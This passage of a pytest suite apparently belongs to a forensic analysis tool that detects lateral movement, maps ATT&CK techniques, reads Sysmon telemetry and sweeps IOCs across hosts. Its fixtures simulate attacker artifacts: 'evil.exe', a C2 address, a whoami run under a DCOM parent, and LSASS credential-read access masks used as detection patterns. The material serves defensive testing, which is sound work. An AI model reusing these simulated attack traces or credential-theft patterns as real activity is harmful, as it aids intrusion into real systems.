                  and "DB-02" in e["detail"])
        assert (ev["ts"], ev["ts_host"]) == ("2026-05-02T09:29:58Z", "2026-05-02T10:30:05Z")
        assert self.c.get("/api/host/NOPE-9").status_code == 404

    def test_questions_across_the_case_and_on_one_host(self):
        a = self.c.post("/api/ask", json={"question": "How did the attacker move between hosts?"}).json()
        assert a["grounded"] and a["tool_calls"][0]["name"] == "case_lateral_movement"
        a = self.c.post("/api/ask", json={"question": "What services were installed?",
                                          "host": "DB-02"}).json()
        assert a["grounded"] and a["tool_calls"][0]["name"] == "service_installs" and "PSEXESVC" in a["text"]

    def test_graph_endpoint_is_grounded_and_served_offline(self):
        g = self.c.get("/api/graph").json()
        ids = {n["id"] for n in g["nodes"]}
        # every edge connects two real nodes — nothing dangling, nothing invented
        assert all(e["source"] in ids and e["target"] in ids for e in g["edges"])
        # the attack path appears as host-to-host pivot edges, labeled with the method
        pivots = [e for e in g["edges"] if e["kind"] == "pivot"]
        assert {e["label"] for e in pivots} == {"PsExec", "WinRM"}
        assert all(e["source"].startswith("host:") and e["target"].startswith("host:") for e in pivots)
        # the shared C2 is one indicator node tied to all three hosts by grounded "seen" edges
        c2 = next(n for n in g["nodes"] if n["id"] == "ioc:203.0.113.45")
        assert c2["kind"] == "indicator" and c2["corroborated"]
        c2_hosts = {e["target"] for e in g["edges"] if e["source"] == c2["id"] and e["kind"] == "seen"}
        assert c2_hosts == {"host:WEB-01", "host:DB-02", "host:DC-01"}

    def test_campaign_routes_need_a_case(self):
        single = TestClient(create_app({"package": PKG}))
        assert single.get("/api/mode").json()["mode"] == "host"
        assert single.get("/api/campaign").status_code == 404
        assert single.get("/api/graph").status_code == 404

    def test_page_is_light_by_default_offline_and_themeable(self):
        html = self.c.get("/").text
        assert "googleapis" not in html and "src=\"http" not in html and "href=\"http" not in html
        root = html[html.index(":root{"):html.index('[data-theme="dark"]')]
        assert "--ink:#f7f2e8" in root and "--text:#2a2016" in root   # warm paper, dark text
        assert 'id="themebtn"' in html and "toggleTheme()" in html
        for view in ("c_overview", "c_path", "c_leads", "c_timeline", "c_clocks", "c_ask"):
            assert f"{view}(){{" in html


class TestServicePersistencePrecision:
    def test_ordinary_installed_services_are_not_persistence(self):
        # the collector writes every installed service as a registry row; a clean host
        # must not map T1543.003 just because it has services
        rows = [{"hive": "HKLM", "key": f"SYSTEM\\CurrentControlSet\\Services\\{n}", "value_name": "ImagePath",
                 "value_data": v, "last_write": "", "category": "service"}
                for n, v in (("Dnscache", "C:\\Windows\\system32\\svchost.exe -k NetworkService"),
                             ("Spooler", "C:\\Windows\\System32\\spoolsv.exe"))]
        assert "T1543.003" not in {t["id"] for t in map_attack(Evidence(host_name="CLEAN", registry=rows))["techniques"]}
        rows.append({"hive": "HKLM", "key": "SYSTEM\\CurrentControlSet\\Services\\FakeSvc",
                     "value_name": "ImagePath", "value_data": "C:\\Windows\\Temp\\f.exe",
                     "last_write": "", "category": "service"})
        t = next(t for t in map_attack(Evidence(host_name="DIRTY", registry=rows))["techniques"]
                 if t["id"] == "T1543.003")
        assert t["count"] == 1 and "FakeSvc" in t["evidence"][0]


class TestResolver:
    def test_short_hex_like_names_resolve_as_names_not_ips(self):
        from afa.lateral import Resolver
        res = Resolver([{"host": "DB02", "ips": ["192.0.2.81"]}, {"host": "dc1.corp.example", "ips": ["192.0.2.82"]}])
        assert res.name("db02") == "DB02" and res.name("DC1") == "dc1.corp.example"
        assert res.name("192.0.2.82") == "dc1.corp.example" and res.name("::ffff:192.0.2.81") == "DB02"
        assert res.name("localhost") is None and res.name("127.0.0.1") is None


# ============================================================================
# v2.3 — busy-host coverage, more ways to move (remote scheduled task, DCOM,
# the source side of RDP), and a reused account named local (T1078.003) or
# domain (T1078.002). Each method is proved from the evidence that shows it and
# quiet where that evidence is absent.
# ============================================================================
import hashlib as _hl

from afa import coverage as _cov
from afa.lateral import account_scope, match_rdp_hash
from afa.tools import collection_coverage, logon_sessions


def _rdp(ts, host, eid, **kw):
    return _ev22(ts, eid, host, channel="Microsoft-Windows-TerminalServices-RDPClient/Operational", **kw)


def _rdp_hash(name):
    return base64.b64encode(_hl.sha256(name.encode("utf-16-le")).digest()).decode()


class TestMoreWaysToMove:
    def _case(self, tmp_path, name, dest_events, dest_net=None):
        """A two-host case: A (compromised) -> B, with B's events as given."""
        case = tmp_path / name
        _pkg(case / "a", "A", {
            "processes.json": [_payload_proc("A", "evil.exe", "2026-05-02T10:00:00Z", "x")],
            "network.json": [_net("192.0.2.91:50000", "198.51.100.8:443", 4100, "evil.exe")]},
            clock=_clock(0.0))
        _pkg(case / "b", "B", {"events.json": dest_events,
                               "network.json": dest_net or [_net("192.0.2.92:50002", "198.51.100.8:443", 1, "idle")]},
            clock=_clock(0.0))
        return correlate_case(case)

    def test_remote_scheduled_task_is_a_pivot(self, tmp_path):
        c = self._case(tmp_path, "schtask", [
            _ev22("2026-05-02T10:05:00Z", 4624, "B", user="svc_t", logon_type="3",
                  src_ip="192.0.2.91", src_host="A", target_domain="CORP"),
            _ev22("2026-05-02T10:05:30Z", 4698, "B", task_name="\\Updater",
                  cmdline="C:\\Windows\\Temp\\u.exe", rpc_locality="0", client_process_id="0",
                  subject_user="svc_t", detail="A scheduled task was created: \\Updater")])
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
        assert hop["method"] == "remote scheduled task (RPC)" and hop["techniques"] == ["T1053.005"]
        task = next(x for x in hop["corroboration"] if x["kind"] == "task")
        assert "remote RPC call" in task["text"] and "RpcCallClientLocality 0" in task["evidence"]
        assert "T1053.005" in {t["id"] for t in c["attack"]["techniques"]}

    def test_a_local_task_after_the_logon_is_weaker_and_not_remote(self, tmp_path):
        # a 4698 with no remote-RPC markers is a task signal but not the remote method
        c = self._case(tmp_path, "localtask", [
            _ev22("2026-05-02T10:05:00Z", 4624, "B", user="svc_t", logon_type="3",
                  src_ip="192.0.2.91", src_host="A"),
            _ev22("2026-05-02T10:05:30Z", 4698, "B", task_name="\\Updater",
                  cmdline="C:\\Windows\\Temp\\u.exe", rpc_locality="1", client_process_id="4312")])
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
        assert hop["method"] == "scheduled task" and hop["techniques"] == ["T1053.005"]
        task = next(x for x in hop["corroboration"] if x["kind"] == "task")
        assert "remote RPC" not in task["text"]

    def test_dcom_remote_execution(self, tmp_path):
        for parent in ("mmc.exe", "dllhost.exe"):
            c = self._case(tmp_path / parent, "dcom", [
                _ev22("2026-05-02T10:05:00Z", 4624, "B", user="svc_d", logon_type="3",
                      src_ip="192.0.2.91", src_host="A"),
                _ev22("2026-05-02T10:05:04Z", 4688, "B", process="cmd.exe", parent_process=parent,
                      cmdline="cmd.exe /c whoami")],
                dest_net=[_net("192.0.2.92:135", "192.0.2.91:50200")])
            hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
            assert hop["method"] == "DCOM remote execution" and hop["techniques"] == ["T1021.003"]
            assert "T1021.003" in {t["id"] for t in c["attack"]["techniques"]}

    def test_rdp_source_side_from_the_client_log(self, tmp_path):
        # the destination's type-10 logon plus the SOURCE's RDP client log (1024 + 1029);
        # the 1029 user-name hash resolves to the account the pivot used
        case = tmp_path / "rdp"
        _pkg(case / "a", "A", {
            "processes.json": [_payload_proc("A", "evil.exe", "2026-05-02T10:00:00Z", "x")],
            "events.json": [
                _rdp("2026-05-02T10:04:58Z", "A", 1024, target_host="B",
                     detail="RDP ClientActiveX is trying to connect to the server (B)"),
                _rdp("2026-05-02T10:04:59Z", "A", 1029, account_hash=_rdp_hash("svc_rdp") + "-",
                     detail="Base64(SHA256(UserName))")],
            "network.json": [_net("192.0.2.91:50000", "198.51.100.8:443", 4100, "evil.exe")]},
            clock=_clock(0.0))
        _pkg(case / "b", "B", {"events.json": [
            _ev22("2026-05-02T10:05:00Z", 4624, "B", user="svc_rdp", logon_type="10",
                  src_ip="192.0.2.91", src_host="A")],
            "network.json": [_net("192.0.2.92:3389", "192.0.2.91:50100")]}, clock=_clock(0.0))
        c = correlate_case(case)
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
        assert hop["method"] == "Remote Desktop (RDP)" and hop["techniques"] == ["T1021.001"]
        rdp = next(x for x in hop["corroboration"] if x["kind"] == "rdp_client")
        assert "connected out by Remote Desktop to B" in rdp["text"]
        assert "user-name hash matches svc_rdp" in rdp["text"]   # the hash resolved to the account

    def test_match_rdp_hash_is_deterministic(self):
        # Windows hashes the bare user name typed; a trailing '-' separator is tolerated
        assert match_rdp_hash(_rdp_hash("Administrator"), ["jdoe", "Administrator"]) == "Administrator"
        assert match_rdp_hash(_rdp_hash("svc") + "-", ["CORP\\svc"]) == "CORP\\svc"  # resolves a domain-qualified candidate
        assert match_rdp_hash(_rdp_hash("nobody"), ["alice", "bob"]) == ""


class TestAccountScope:
    DC = {"computer": "DC-01", "netbios_domain": "CORP", "domain": "corp.example", "domain_joined": True}

    def test_domain_account(self):
        s = account_scope("svc_backup", "CORP", self.DC)
        assert s["id"] == "T1078.002" and s["scope"] == "domain"
        s2 = account_scope("svc_backup", "corp.example", self.DC)
        assert s2["id"] == "T1078.002"

    def test_local_account(self):
        s = account_scope("Administrator", "DC-01", self.DC)
        assert s["id"] == "T1078.003" and s["scope"] == "local" and "own computer name" in s["basis"]

    def test_builtin_and_missing_are_not_classified(self):
        assert account_scope("SYSTEM", "NT AUTHORITY", self.DC) == {}
        assert account_scope("svc", "", self.DC) == {}
        assert account_scope("svc", "CORP", {}) == {}      # no host meta: can't place it

    def test_a_trusted_domain_is_still_a_domain_account(self):
        s = account_scope("vendor", "OTHERCORP", self.DC)
        assert s["id"] == "T1078.002" and "not DC-01's computer name" in s["basis"]

    def test_local_pivot_account_in_a_case(self, tmp_path):
        case = tmp_path / "local"
        _pkg(case / "a", "A", {
            "processes.json": [_payload_proc("A", "evil.exe", "2026-05-02T10:00:00Z", "x")],
            "network.json": [_net("192.0.2.91:50000", "198.51.100.8:443", 4100, "evil.exe")]},
            clock=_clock(0.0))
        # B's logon uses a LOCAL account (its domain is B's own computer name)
        _pkg(case / "b", "B", {"events.json": [
            _ev22("2026-05-02T10:05:00Z", 4624, "B", user="svcadmin", logon_type="3",
                  src_ip="192.0.2.91", src_host="A", target_domain="B")]},
            clock=_clock(0.0))
        # tell the loader B's own name via the manifest host block
        m = json.loads((case / "b" / "manifest.json").read_text())
        m["host"] = {"computer": "B", "netbios_domain": "", "domain": "", "domain_joined": False}
        (case / "b" / "manifest.json").write_text(json.dumps(m))
        _rehash_manifest(case / "b")
        c = correlate_case(case)
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
        assert hop["account_scope"]["id"] == "T1078.003" and hop["account_scope"]["scope"] == "local"
        assert "T1078.003" in {t["id"] for t in c["attack"]["techniques"]}


class TestBusyHostCoverage:
    def setup_method(self):
        from afa.package import load_package
        self.dc, _ = load_package(f"{CASE}/dc-01")
        self.web, _ = load_package(f"{CASE}/web-01")

    def test_dc_logon_coverage_is_partial_and_named(self):
        assert _cov.has_coverage(self.dc)
        s = _cov.logon_summary(self.dc)
        assert not s["complete"] and s["partial_before"] == "2026-05-02T06:10:00Z"
        assert 4624 in [r["event_id"] for r in s["capped"]]
        # the counted-not-kept combinations are surfaced for review
        assert any(cmb["account"] == "monitor" for cmb in s["counted_combinations"])

    def test_web_logon_coverage_is_complete(self):
        s = _cov.logon_summary(self.web)
        assert s["complete"] and not s["capped"]

    def test_reaches_back_to(self):
        assert _cov.reaches_back_to(self.dc, 4624) == "2026-05-02T06:10:00Z"

    def test_tool_reports_coverage_and_window(self):
        r = collection_coverage(self.dc)
        assert r["recorded"] and r["window"]["days"] == 7 and r["window"]["max_events"] == 2000
        assert any(i["event_id"] == 4624 and i["capped"] for i in r["items"])

    def test_tool_on_a_package_without_coverage(self):
        from afa.loader import Evidence
        assert collection_coverage(Evidence(host_name="X"))["recorded"] is False

    def test_case_surfaces_the_coverage_note(self):
        c = correlate_case(CASE)
        assert any("complete only back to 2026-05-02T06:10:00Z" in n for n in c["notes"])
        assert c["coverage"]["hosts"]

    def test_case_coverage_question_is_grounded(self):
        from afa.case_tools import case_tool_names
        assert "case_coverage" in case_tool_names()
        oc = open_case(CASE)
        a = CaseOfflinePlanner().investigate("Did we collect far enough back on every host?", oc)
        assert a.tool_calls[0].name == "case_coverage"
        assert "DC-01" in a.text and "complete back to" in a.text


class TestLogonSessionsTool:
    def setup_method(self):
        from afa.package import load_package
        self.db, _ = load_package(f"{CASE}/db-02")

    def test_names_the_domain_account(self):
        r = logon_sessions(self.db)
        assert r["count"] >= 1 and r["domain_count"] >= 1
        hit = next(i for i in r["items"] if i["account"] == "svc_backup")
        assert hit["scope"] == "domain" and hit["domain"] == "CORP" and hit["auth_package"] == "NTLM"

    def test_planner_routes_to_logon_sessions(self):
        ev, _ = load_package(f"{CASE}/db-02")
        a = OfflinePlanner().investigate("Was svc_backup a local or domain account?", ev)
        assert a.tool_calls[0].name == "logon_sessions"


class TestRemoteScheduledTaskTool:
    def test_flags_a_task_created_from_another_host(self):
        ev = Evidence(host_name="S-9", events=[
            _ev22("2026-05-02T10:00:00Z", 4698, "S-9", task_name="\\Evil",
                  cmdline="C:\\Windows\\Temp\\e.exe", rpc_locality="0", client_process_id="0"),
            _ev22("2026-05-02T10:05:00Z", 4698, "S-9", task_name="\\Local",
                  cmdline="C:\\Tools\\backup.exe", rpc_locality="1", client_process_id="900")])
        r = scheduled_tasks(ev)
        assert r["count"] == 2 and r["remote_created_count"] == 1
        assert r["remote_created"][0]["task_name"] == "\\Evil"


# --------------------------------------------------------------------------
# Sysmon-when-present: the image-load / in-memory telemetry Windows built-in
# auditing cannot record. Each resolver must fire on the real event AND stay
# silent on a host without Sysmon (present=False, no finding, no error).
# --------------------------------------------------------------------------
from afa import sysmon as _sysmon
from afa.case_tools import case_sysmon
from afa.normalize import normalize_sysmon
from afa.sysmon import (dns_queries, image_loads, process_injection,
                        sysmon_events, sysmon_findings, sysmon_network)


def _sy(eid, **kw):
    r = {"event_id": eid, "channel": "sysmon", "ts": "2026-05-02T09:14:00Z",
         "computer": "WS1", "detail": f"sysmon {eid}"}
    r.update(kw)
    return r


class TestSysmonLoadingAndAbsence:
    def test_sample_web01_has_sysmon_and_dc01_does_not(self):
        web, _ = load_package("examples/sample-case/web-01")
        dc, _ = load_package("examples/sample-case/dc-01")
        assert _sysmon.present(web) and len(web.sysmon) == 12
        assert not _sysmon.present(dc) and dc.sysmon == []

    def test_sysmon_json_is_custody_checked(self, tmp_path):
        dst = _copy_case(tmp_path)
        # tamper with sysmon.json and do NOT rehash -> analysis must refuse the package
        (dst / "web-01" / "sysmon.json").write_text("[]")
        with pytest.raises(ValueError):
            load_package(dst / "web-01")

    def test_every_resolver_quiet_on_empty_evidence(self):
        ev = Evidence()
        for fn in (process_injection, image_loads, dns_queries, sysmon_network,
                   sysmon_events, sysmon_findings):
            r = fn(ev)
            assert r["count"] == 0 and r["present"] is False

    def test_no_sysmon_only_technique_on_a_host_without_sysmon(self):
        ev, _ = load_package(PKG)  # the bundled single host ran no Sysmon
        assert not _sysmon.present(ev)
        ids = {t["id"] for t in map_attack(ev)["techniques"]}
        for only in ("T1055.012", "T1574.002", "T1014", "T1071.004", "T1006", "T1564.004"):
            assert only not in ids


class TestSysmonResolvers:
    def setup_method(self):
        self.web, _ = load_package("examples/sample-case/web-01")

    def test_injection_fires(self):
        r = process_injection(self.web)
        assert r["present"] and r["remote_threads"] and r["lsass_access"] and r["tampering"]
        assert r["remote_threads"][0]["technique"] == "T1055"
        assert r["lsass_access"][0]["technique"] == "T1003.001"

    def test_lsass_access_mask_discriminates(self):
        # VM_READ (0x10) into lsass = credential read; a query-only handle is not flagged
        ev = Evidence(sysmon=[
            _sy(10, source_image="C:\\Users\\Public\\a.exe", target_image="C:\\Windows\\System32\\lsass.exe", granted_access="0x1010"),
            _sy(10, source_image="b.exe", target_image="C:\\Windows\\System32\\lsass.exe", granted_access="0x1400"),
        ], coverage={"sysmon_present": True})
        acc = process_injection(ev)["process_access"]
        assert len(acc) == 1 and acc[0]["technique"] == "T1003.001"

    def test_sideload_reasons_and_driver(self):
        r = image_loads(self.web)
        assert r["sideload_count"] >= 1 and r["drivers"]
        assert any("user-writable" in "; ".join(s["reasons"]) for s in r["sideloads"])

    def test_sideload_quiet_on_a_clean_system_dll(self):
        ev = Evidence(sysmon=[
            _sy(7, image="C:\\Program Files\\App\\app.exe",
                image_loaded="C:\\Windows\\System32\\version.dll", signed="true", signature_status="Valid"),
        ], coverage={"sysmon_present": True})
        assert image_loads(ev)["sideload_count"] == 0

    def test_dns_and_network_flagging(self):
        assert dns_queries(self.web)["flagged"]
        assert sysmon_network(self.web)["flagged"]

    def test_findings_cover_every_group(self):
        groups = set(sysmon_findings(self.web)["groups"])
        for g in ("injection", "lsass_access", "tampering", "sideloads", "drivers",
                  "network_c2", "dns_c2", "timestomp", "wmi", "raw_access", "ads", "masquerade"):
            assert g in groups, g


class TestSysmonAttackMapping:
    def test_sysmon_techniques_are_each_evidence_backed(self):
        web, _ = load_package("examples/sample-case/web-01")
        techs = {t["id"]: t for t in map_attack(web)["techniques"]}
        for tid in ("T1003.001", "T1055", "T1055.012", "T1574.002", "T1014",
                    "T1071.001", "T1071.004", "T1070.006", "T1546.003",
                    "T1006", "T1564.004", "T1036.005"):
            assert tid in techs, tid
            assert techs[tid]["evidence"], f"{tid} has no supporting evidence row"

    def test_pipe_lateral_attributes_to_the_target(self):
        case = open_case(CASE)
        by_id = {t["id"]: t for t in case.campaign["attack"]["techniques"]}
        # the PsExec pipe (Sysmon 17) is on the TARGET DB-02, not the source WEB-01
        assert "DB-02" in by_id["T1021.002"]["hosts"] and "WEB-01" not in by_id["T1021.002"]["hosts"]


class TestSysmonIngestAndTools:
    def test_normalize_passthrough_and_raw(self, tmp_path):
        native = tmp_path / "native.json"
        native.write_text(json.dumps([{"event_id": 7, "channel": "sysmon", "ts": "2026-05-02T09:00:00Z",
                                        "image_loaded": "C:\\x.dll"}]))
        rows = normalize_sysmon(native)
        assert rows[0]["event_id"] == 7 and rows[0]["image_loaded"] == "C:\\x.dll"
        # a raw SIEM/Get-WinEvent-style row with Sysmon field names
        raw = tmp_path / "raw.json"
        raw.write_text(json.dumps([{"EventID": "8", "UtcTime": "2026-05-02 09:14:00",
                                    "SourceImage": "C:\\a.exe",
                                    "TargetImage": "C:\\Windows\\System32\\lsass.exe"}]))
        r = normalize_sysmon(raw)[0]
        assert r["event_id"] == 8 and r["source_image"] == "C:\\a.exe" and r["channel"] == "sysmon"

    def test_sysmon_events_tool_reports_presence_and_counts(self):
        web, _ = load_package("examples/sample-case/web-01")
        r = sysmon_events(web)
        assert r["present"] and r["total"] == 12 and r["by_event_id"].get(8) == 1
        assert sysmon_events(web, event_id=8)["count"] == 1


class TestSysmonPlanner:
    def setup_method(self):
        self.web, _ = load_package("examples/sample-case/web-01")
        self.dc, _ = load_package("examples/sample-case/dc-01")

    def test_routes_injection_sideload_dns(self):
        p = OfflinePlanner()
        a = p.investigate("Was there any process injection on this host?", self.web)
        assert any(c.name == "process_injection" for c in a.tool_calls) and a.grounded
        a = p.investigate("Any sign of DLL sideloading or unsigned module loads?", self.web)
        assert any(c.name == "image_loads" for c in a.tool_calls)
        a = p.investigate("Show the DNS queries per process", self.web)
        assert any(c.name == "dns_queries" for c in a.tool_calls)

    def test_honest_answer_on_a_host_without_sysmon(self):
        a = OfflinePlanner().investigate("Was there any process injection?", self.dc)
        assert any(c.name == "process_injection" for c in a.tool_calls)
        assert "no sysmon" in a.text.lower()

    def test_case_sysmon_tool(self):
        r = case_sysmon(open_case(CASE))
        assert set(r["hosts_with_sysmon"]) == {"WEB-01", "DB-02"}
        assert r["hosts_without_sysmon"] == ["DC-01"] and r["count"] >= 13


# --------------------------------------------------------------------------
# IOC sweep (fleet hunt): run an intel list across every host, grounded, and
# report which indicators are clean. The enterprise "I have intel, sweep the
# fleet" capability.
# --------------------------------------------------------------------------
from afa.case_tools import (build_case_graph, case_auto_sweep, case_ioc_sweep,
                            gather_case_indicators, sweep_indicators)
from afa.intel import classify, parse_intel


class TestIntelParsing:
    def test_classification(self):
        cases = {
            "203.0.113.45": "ipv4",
            "A94A8FE5CCB19BA61C4C0873D391E987982FBBD3": "sha1",
            "d" * 64: "sha256",
            "e" * 32: "md5",
            "updates.example-c2.test": "domain",
            "http://cdn.example-update.test/x.exe": "url",
            "version.dll": "filename",
            "svchost.exe": "filename",
            "C:\\Users\\Public\\svchost.exe": "path",
            "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run": "registry",
            "svc_backup": "account",
        }
        for value, expect in cases.items():
            assert classify(value) == expect, (value, classify(value))

    def test_parse_handles_comments_labels_types_and_dedupe(self):
        text = ("# full-line comment\n"
                "203.0.113.45   # C2 server\n"
                "sha1=A94A8FE5CCB19BA61C4C0873D391E987982FBBD3\n"
                "203.0.113.45\n"          # duplicate -> dropped
                "\n"
                "updates.example-c2.test\n")
        iocs = parse_intel(text)
        assert len(iocs) == 3
        c2 = next(i for i in iocs if i["value"] == "203.0.113.45")
        assert c2["type"] == "ipv4" and c2["label"] == "C2 server"
        assert next(i for i in iocs if i["value"].startswith("A94A8"))["type"] == "sha1"

    def test_parse_reads_a_file(self, tmp_path):
        p = tmp_path / "iocs.txt"
        p.write_text("203.0.113.45  # c2\nnotmalware.example\n")
        iocs = parse_intel(str(p))
        assert [i["value"] for i in iocs] == ["203.0.113.45", "notmalware.example"]


class TestIocSweep:
    def setup_method(self):
        self.case = open_case(CASE)

    def test_hits_and_misses_are_grounded(self):
        r = case_ioc_sweep(self.case, iocs=[
            "203.0.113.45", "svc_backup", "198.51.100.99", "d" * 64])
        assert r["ioc_count"] == 4 and r["hits"] == 2 and r["clean"] == 2
        by_value = {x["value"]: x for x in r["results"]}
        assert by_value["203.0.113.45"]["hit"] and by_value["203.0.113.45"]["host_count"] == 3
        assert not by_value["198.51.100.99"]["hit"] and by_value["198.51.100.99"]["hosts"] == []
        # every example hit names a host, a package and an artifact file, and shows the value
        for ex in by_value["203.0.113.45"]["examples"]:
            assert ex["host"] and ex["package"] and ex["artifact"].endswith(".json")
            assert "203.0.113.45" in ex["what"]

    def test_sweep_finds_a_sysmon_only_ioc(self):
        # the C2 domain appears only in WEB-01's Sysmon DNS; proves sysmon is swept
        r = case_ioc_sweep(self.case, iocs=["updates.example-c2.test"])
        res = r["results"][0]
        assert res["hit"] and [h["host"] for h in res["hosts"]] == ["WEB-01"]
        assert any(e["artifact"] == "sysmon.json" for e in res["examples"])

    def test_sweep_accepts_strings_and_dicts(self):
        a = sweep_indicators(
            [(h, ev, self.case.packages.get(h, "")) for h, ev in self.case.evidence.items()],
            ["203.0.113.45"])
        b = sweep_indicators(
            [(h, ev, self.case.packages.get(h, "")) for h, ev in self.case.evidence.items()],
            [{"value": "203.0.113.45", "type": "ipv4", "label": ""}])
        assert a["hits"] == b["hits"] == 1

    def test_no_iocs_is_an_honest_error_not_a_crash(self):
        r = case_ioc_sweep(self.case, iocs=[])
        assert r.get("error") and r["ioc_count"] == 0 and r["hits"] == 0

    def test_sample_intel_file_sweeps_the_sample_case(self):
        r = case_ioc_sweep(self.case, intel_path="examples/sample-iocs.txt")
        assert r["ioc_count"] == 9 and r["hits"] == 6 and r["clean"] == 3
        assert set(r["hosts_affected"]) == {"WEB-01", "DB-02", "DC-01"}

    def test_cli_sweep_runs_and_reports(self):
        from typer.testing import CliRunner

        from afa.cli import app
        res = CliRunner().invoke(app, ["sweep", "--packages", CASE, "--manual-only",
                                       "--ioc", "203.0.113.45", "--ioc", "198.51.100.99"])
        assert res.exit_code == 0
        assert "IOC SWEEP" in res.stdout
        assert "HIT" in res.stdout and "203.0.113.45" in res.stdout
        assert "MISS" in res.stdout


class TestAutoSweep:
    """The sweep seeded from the forensic analysis's own indicators (the closed DFIR loop)."""

    def setup_method(self):
        self.case = open_case(CASE)

    def test_gather_pulls_the_analysis_own_indicators_with_origin(self):
        g = gather_case_indicators(self.case)
        by_value = {i["value"]: i for i in g}
        # the C2, the dropper hash and the reused account the analysis extracted are all present
        assert "203.0.113.45" in by_value
        assert "svc_backup" in by_value
        assert any(v.upper().startswith("A94A8FE5") for v in by_value)
        # each indicator records WHERE it came from, and a shared one names both sources
        assert by_value["203.0.113.45"]["origins"], "every gathered indicator carries its origin"
        acct = by_value["svc_backup"]["origins"]
        assert any("analysis of" in o for o in acct) and any("shared across" in o for o in acct)

    def test_auto_sweep_finds_the_planted_indicators_across_the_fleet(self):
        r = case_auto_sweep(self.case)
        assert r["from_analysis"] is True and r["ioc_count"] >= 6
        by_value = {x["value"]: x for x in r["results"]}
        # the C2 the analysis surfaced is swept and confirmed on all three hosts
        c2 = by_value["203.0.113.45"]
        assert c2["hit"] and {h["host"] for h in c2["hosts"]} == {"WEB-01", "DB-02", "DC-01"}
        # and it is corroborated: more than one independent source pointed at it / it spreads
        assert c2["corroboration"]["corroborated"] and c2["corroboration"]["sources"] >= 2

    def test_a_single_host_finding_is_shown_spreading_to_the_fleet(self):
        # svc_backup is first surfaced by WEB-01's analysis; the sweep must show the spread
        r = case_auto_sweep(self.case)
        acct = {x["value"]: x for x in r["results"]}["svc_backup"]
        assert acct["host_count"] == 3, "the reused account reaches every host once swept"
        # the per-host correlation view lists which indicators cluster on each machine
        assert {b["host"] for b in r["by_host"]} == {"WEB-01", "DB-02", "DC-01"}
        assert any("svc_backup" in b["indicators"] for b in r["by_host"])

    def test_analyst_intel_merges_on_top_without_losing_analysis_origin(self):
        # a clean analyst IOC is added; a value also in the analysis gains an analyst origin
        r = case_auto_sweep(self.case, iocs=["198.51.100.99", "203.0.113.45"])
        by_value = {x["value"]: x for x in r["results"]}
        assert not by_value["198.51.100.99"]["hit"]  # analyst-only, clean
        origins = by_value["203.0.113.45"]["origins"]
        assert any("analysis of" in o for o in origins) and any("analyst intel" in o for o in origins)

    def test_cli_auto_sweep_is_the_default(self):
        from typer.testing import CliRunner

        from afa.cli import app
        res = CliRunner().invoke(app, ["sweep", "--packages", CASE])
        assert res.exit_code == 0
        assert "seeded from the forensic analysis" in res.stdout
        assert "corroborated" in res.stdout and "CORRELATION" in res.stdout


class TestCaseGraph:
    """The campaign network graph that the console draws — every edge traced to evidence."""

    def setup_method(self):
        self.g = build_case_graph(open_case(CASE))

    def test_hosts_and_the_attack_path_are_the_backbone(self):
        hosts = {n["id"]: n for n in self.g["nodes"] if n["kind"] == "host"}
        assert set(hosts) == {"host:WEB-01", "host:DB-02", "host:DC-01"}
        assert hosts["host:WEB-01"]["entry"] and hosts["host:WEB-01"]["role"] == "entry"
        pivots = [e for e in self.g["edges"] if e["kind"] == "pivot"]
        # the two hops appear as directed host-to-host edges, in order, labeled with the method
        assert [(e["source"], e["target"], e["label"]) for e in pivots] == [
            ("host:WEB-01", "host:DB-02", "PsExec"), ("host:DB-02", "host:DC-01", "WinRM")]

    def test_every_edge_is_grounded_no_dangling_nodes(self):
        ids = {n["id"] for n in self.g["nodes"]}
        assert all(e["source"] in ids and e["target"] in ids for e in self.g["edges"])
        # every "seen" edge carries the artifacts it hit in — it traces to a row
        for e in self.g["edges"]:
            if e["kind"] == "seen":
                assert e["artifacts"] and e["hits"] >= 1

    def test_a_shared_indicator_connects_the_whole_fleet(self):
        c2 = next(n for n in self.g["nodes"] if n["id"] == "ioc:203.0.113.45")
        assert c2["kind"] == "indicator" and c2["type"] == "ipv4" and c2["corroborated"]
        hosts = {e["target"] for e in self.g["edges"] if e["source"] == c2["id"]}
        assert hosts == {"host:WEB-01", "host:DB-02", "host:DC-01"}
        # the C2's origins name the analysis that surfaced it, so the node is traceable
        assert any("analysis of" in o for o in c2["origins"])

    def test_only_indicators_that_hit_become_nodes(self):
        # a clean/absent value (never in the evidence) must not appear as a node
        assert not any(n["label"] == "198.51.100.99" for n in self.g["nodes"])
        # every indicator node has at least one edge — nothing floats unconnected
        ind = [n["id"] for n in self.g["nodes"] if n["kind"] == "indicator"]
        linked = {e["source"] for e in self.g["edges"]} | {e["target"] for e in self.g["edges"]}
        assert all(i in linked for i in ind)


# ==========================================================================
# v2.8 — evidence that holds up in a customer report: every event carries its
# record number in the original log, raw .evtx exports are custody-checked files,
# the new event types are read by grounded tools, and evidence that arrives from
# the customer is hashed into a chained register.
# ==========================================================================
import hashlib as _hashlib
import zipfile as _zipfile

from afa import sources as _sources
from afa.normalize import EVENT_KEYS as _EVENT_KEYS, is_log_clear, normalize_events as _norm_events
from afa.register import intake as _intake, verify as _reg_verify
from afa.report import render_html as _render_html
from afa.tools import (dc_authentication, defender_detections, directory_changes, dispatch as _dispatch,
                       event_source, group_changes, inbound_rdp, powershell_engine, share_access, tool_names)

CASE_DIR = "examples/sample-case"


def _row(**kw):
    """One normalized event row: every key present, "" by default."""
    r = {k: "" for k in _EVENT_KEYS}
    r.update(kw)
    return r


def _sha(b: bytes) -> str:
    return _hashlib.sha256(b).hexdigest().upper()


def _pkg_with_raw(tmp_path, raw_bytes=b"ElfFile\x00raw-security-log"):
    """db-02 from the sample case, plus a raw Security.evtx recorded in its manifest."""
    dst = tmp_path / "db-02"
    shutil.copytree(f"{CASE_DIR}/db-02", dst)
    (dst / "evtx").mkdir()
    (dst / "evtx" / "Security.evtx").write_bytes(raw_bytes)
    m = json.loads((dst / "manifest.json").read_text())
    sha = _sha(raw_bytes)
    m["files"].append({"name": "evtx/Security.evtx", "sha256": sha, "count": 0, "raw": True})
    m["raw_logs"] = [{"channel": "Security", "name": "evtx/Security.evtx", "sha256": sha, "source_sha256": sha,
                      "size": len(raw_bytes), "match": True, "exported_at": "2026-05-02T10:30:30Z", "error": ""}]
